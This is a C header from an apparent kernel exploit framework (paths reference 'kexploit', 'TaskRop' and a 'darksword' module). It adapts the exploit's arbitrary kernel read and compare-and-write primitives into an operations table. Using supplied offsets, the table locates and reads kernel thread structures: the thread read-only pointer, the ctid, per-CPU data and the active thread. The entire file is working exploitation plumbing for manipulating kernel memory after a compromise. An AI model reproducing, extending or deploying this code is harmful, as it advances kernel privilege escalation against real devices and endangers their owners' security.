// Experimental adapter for EagleGuardReceiptCandidate.h. It is not linked to
// RemoteCall; callers must still own uncertain receipts and validate offsets.
#ifndef EAGLE_GUARD_DARKSWORD_ADAPTER_CANDIDATE_H
#define EAGLE_GUARD_DARKSWORD_ADAPTER_CANDIDATE_H

#include "../../EagleSources/kexploit/TaskRop/EagleGuardReceiptCandidate.h"
#include "../../EagleSources/kexploit/darksword.h"

typedef struct {
    uint32_t tro_offset;
    uint32_t ctid_offset;
    uint32_t thread_cpu_data_offset;
    uint32_t cpu_active_thread_offset;
} EGDarkSwordOffsets;

static inline bool egds_address(uint64_t base, uint32_t offset,
                                uint64_t *address) {
    return address && offset != 0 &&
        !__builtin_add_overflow(base, (uint64_t)offset, address);
}

static inline bool egds_read32(void *context, uint64_t address, uint32_t *value) {
    (void)context;
    return value && ds_kread_checked(address, value, sizeof(*value));
}

static inline bool egds_read64(void *context, uint64_t address, uint64_t *value) {
    (void)context;
    return value && ds_kread_checked(address, value, sizeof(*value));
}

static inline bool egds_read_span(void *context, uint64_t address,
                                  uint8_t out[EG_WRITE_SPAN_SIZE]) {
    (void)context;
    return out && ds_kread_checked(address, out, EG_WRITE_SPAN_SIZE);
}

static inline bool egds_write32(void *context, uint64_t address,
                                uint32_t expected, uint32_t desired) {
    (void)context;
    return ds_kwrite32_checked_compare(address, expected, desired);
}

static inline bool egds_write64(void *context, uint64_t address,
                                uint64_t expected, uint64_t desired) {
    (void)context;
    return ds_kwrite64_checked_compare(address, expected, desired);
}

static inline bool egds_thread_identity(void *context, uint64_t thread,
                                        uint64_t *tro, uint64_t *ctid) {
    const EGDarkSwordOffsets *offsets = context;
    uint64_t tro_address = 0, ctid_address = 0, tro_value = 0;
    uint32_t ctid_value = 0;
    if (!offsets || !tro || !ctid ||
        !egds_address(thread, offsets->tro_offset, &tro_address) ||
        !egds_address(thread, offsets->ctid_offset, &ctid_address) ||
        !ds_kread_checked(tro_address, &tro_value, sizeof(tro_value)) ||
        !ds_kread_checked(ctid_address, &ctid_value, sizeof(ctid_value)) ||
        !tro_value || !ctid_value) return false;
    *tro = tro_value;
    *ctid = ctid_value;
    return true;
}

static inline bool egds_cpu_active_thread(void *context, uint64_t cpu_data,
                                           uint64_t *thread) {
    const EGDarkSwordOffsets *offsets = context;
    uint64_t address = 0, active = 0;
    if (!offsets || !thread ||
        !egds_address(cpu_data, offsets->cpu_active_thread_offset, &address) ||
        !ds_kread_checked(address, &active, sizeof(active)) || !active) return false;
    *thread = active;
    return true;
}

static inline bool egds_thread_cpu_data(void *context, uint64_t thread,
                                        uint64_t *cpu_data) {
    const EGDarkSwordOffsets *offsets = context;
    uint64_t address = 0, value = 0;
    if (!offsets || !cpu_data ||
        !egds_address(thread, offsets->thread_cpu_data_offset, &address) ||
        !ds_kread_checked(address, &value, sizeof(value)) || !value) return false;
    *cpu_data = value;
    return true;
}

static const EGOps egds_guard_ops = {
    .read32 = egds_read32,
    .read64 = egds_read64,
    .read_write_span = egds_read_span,
    .write32_compare = egds_write32,
    .write64_compare = egds_write64,
    .thread_identity = egds_thread_identity,
    .thread_cpu_data = egds_thread_cpu_data,
    .cpu_active_thread = egds_cpu_active_thread,
};

#endif
